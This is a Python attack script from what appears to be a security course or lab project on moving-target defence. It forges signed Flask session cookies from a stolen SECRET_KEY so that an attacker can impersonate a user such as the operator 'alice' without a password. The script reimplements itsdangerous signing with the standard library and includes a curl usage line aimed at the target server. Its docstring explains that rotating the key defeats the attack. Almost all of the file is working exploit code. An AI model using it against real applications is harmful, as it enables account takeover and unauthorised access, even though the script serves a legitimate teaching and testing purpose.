#!/usr/bin/env python3
"""
Forge a Flask session cookie from a stolen SECRET_KEY (Project 2, MTD -- foothold 3).

A Flask session is NOT stored on the server: the cookie itself carries the session dict
(e.g. {"user": "alice"}) plus an HMAC signature. On every request the server re-checks that
signature with SECRET_KEY and, if it matches, trusts the contents. So whoever holds SECRET_KEY
can mint a cookie the server cannot distinguish from a real one -- an operator session with no
password, no /login and no shell. The APT reads SECRET_KEY out of the API's process environment
(apt_chain.py, stage 4); this turns it into a usable cookie.

This reproduces Flask's own signing (itsdangerous URLSafeTimedSerializer, salt "cookie-session",
HMAC-SHA1 key derivation) with the standard library only, so it runs on the attacker box with no
extra packages -- and, unlike minting it through a live API, it works OFFLINE with a key captured
earlier. That is exactly why rotation matters: once SECRET_KEY changes, every cookie forged with
the old key fails the signature check (step 2).

Usage:
    python3 forge_cookie.py --secret-key <hex key> --user alice
    # then:  curl -H "Cookie: session=<output>" http://<lb>/readings   -> 200, not 401

Limitation: assumes Flask's default cookie session (signed, not encrypted) and its default
settings, which is what apps/api/app.py uses. A rotated key, or a server-side session store,
breaks it -- both are discussed in docs/faults/mtd.md.
"""
import argparse
import base64
import hashlib
import hmac
import json
import time
import zlib


def _b64(raw: bytes) -> bytes:
    # itsdangerous uses URL-safe base64 with the padding stripped.
    return base64.urlsafe_b64encode(raw).rstrip(b"=")


def forge(secret_key: str, data: dict, salt: bytes = b"cookie-session") -> str:
    # 1. Serialize the session dict exactly as Flask does: compact JSON, then (only if it actually
    #    gets smaller) zlib-compressed with a leading '.' marker.
    payload = json.dumps(data, separators=(",", ":")).encode()
    compressed = zlib.compress(payload)
    if len(compressed) < len(payload) - 1:
        body = b"." + _b64(compressed)
    else:
        body = _b64(payload)

    # 2. Derive the signing key from SECRET_KEY and the salt (key_derivation="hmac", SHA1).
    key = hmac.new(secret_key.encode(), salt, hashlib.sha1).digest()

    # 3. Append the timestamp (big-endian minimal bytes, URL-safe base64), then sign body+timestamp.
    now = int(time.time())
    ts = _b64(now.to_bytes((now.bit_length() + 7) // 8, "big"))
    signed = body + b"." + ts
    sig = _b64(hmac.new(key, signed, hashlib.sha1).digest())
    return (signed + b"." + sig).decode()


def main() -> None:
    ap = argparse.ArgumentParser(description="Forge a Flask session cookie from a stolen SECRET_KEY")
    ap.add_argument("--secret-key", required=True, help="the stolen SECRET_KEY (apt_chain.py stage 4)")
    ap.add_argument("--user", default="alice", help="username to impersonate (default: the operator alice)")
    args = ap.parse_args()
    print(forge(args.secret_key, {"user": args.user}))


if __name__ == "__main__":
    main()
